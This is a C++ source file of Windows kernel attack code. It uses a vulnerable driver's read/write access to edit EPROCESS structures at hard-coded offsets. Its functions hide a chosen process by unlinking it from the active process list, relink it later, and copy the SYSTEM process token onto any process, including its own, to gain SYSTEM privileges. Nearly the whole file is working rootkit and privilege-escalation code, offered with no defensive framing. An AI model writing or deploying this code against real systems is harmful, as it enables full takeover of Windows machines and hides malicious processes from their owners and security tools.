#include "eprocess.h"

//thx for reading my code ;)

UINT64 getprocessbypid(VulnerableDriver& driver, UINT64 pid)
{
    UINT64 listEntry = driver.GetEPROCESS();
    UINT64 firstEntry = listEntry;

    while (true)
    {
        UINT64 currentpid;
        driver.Read(&currentpid, listEntry + 0x1d0, 0x8);
        if (currentpid == pid) {
            return listEntry;
        }
        driver.Read(&listEntry, listEntry + 0x1d8, 0x8);

        listEntry -= 0x1d8;

        if (listEntry == firstEntry)
            break;
    }
    return NULL;
}



void hideprocessbypid(VulnerableDriver& driver, UINT64 pid) {

    // patching linked list.
    UINT64 entrytomodify = getprocessbypid(driver, pid);
    UINT64 forward;
    driver.Read(&forward, entrytomodify + 0x1d8, 0x8);

    UINT64 backward;
    driver.Read(&backward, entrytomodify + 0x1d8 + 0x8, 0x8);
    // go forward -> then patch the backward to = the backward

    // go backwards -> patch the forwards  to the forwards 

    // walk the forwards and patch
    // forward patch should be the same
    driver.Write(forward + 0x8, backward);
    driver.Write(backward, forward);
}


void tokenupgrader(VulnerableDriver& driver, UINT64 pid) {
    UINT64 processtoupgrade = getprocessbypid(driver, pid);

    UINT64 systemeprocess = getprocessbypid(driver, 4);

    UINT64 systemtoken;
    driver.Read(&systemtoken, systemeprocess + 0x248, 0x8);

    driver.Write(processtoupgrade + 0x248, systemtoken);
    //this should work
}

void tokenupgradebyaddr(VulnerableDriver& driver, UINT64 addr) {
    UINT64 systemeprocess = getprocessbypid(driver, 4);
    UINT64 systemtoken;
    driver.Read(&systemtoken, systemeprocess + 0x248, 0x8);
    driver.Write(addr + 0x248, systemtoken);
}

void unhidebyaddr(VulnerableDriver& driver, UINT64 addr) { //puts the address after system bc thats stable i guess
    UINT64 systemeprocess = getprocessbypid(driver, 4);
    UINT64 sysflink;
    driver.Read(&sysflink, systemeprocess + 0x1d8, 0x8);
    //patching your own program by changing the blink -> the flink of system
    driver.Write(addr + 0x1d8 + 0x8, systemeprocess + 0x1d8);
    //now patch your flink -> the old flink
    driver.Write(addr + 0x1d8, sysflink);
    //patch the old flink's blink to your own flink. 
    driver.Write(sysflink + 0x8, addr + 0x1d8);
    //patching the system process, changes flink -> my own flink
    driver.Write(systemeprocess + 0x1d8, addr + 0x1d8);
}

UINT64 getntoskrnlbase(VulnerableDriver& driver) { 
    DWORD myPid = GetCurrentProcessId();
    tokenupgrader(driver, myPid);
    LPVOID drivers[1024];
    DWORD filler;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &filler)){
        return (UINT64)drivers[0];
    }
}

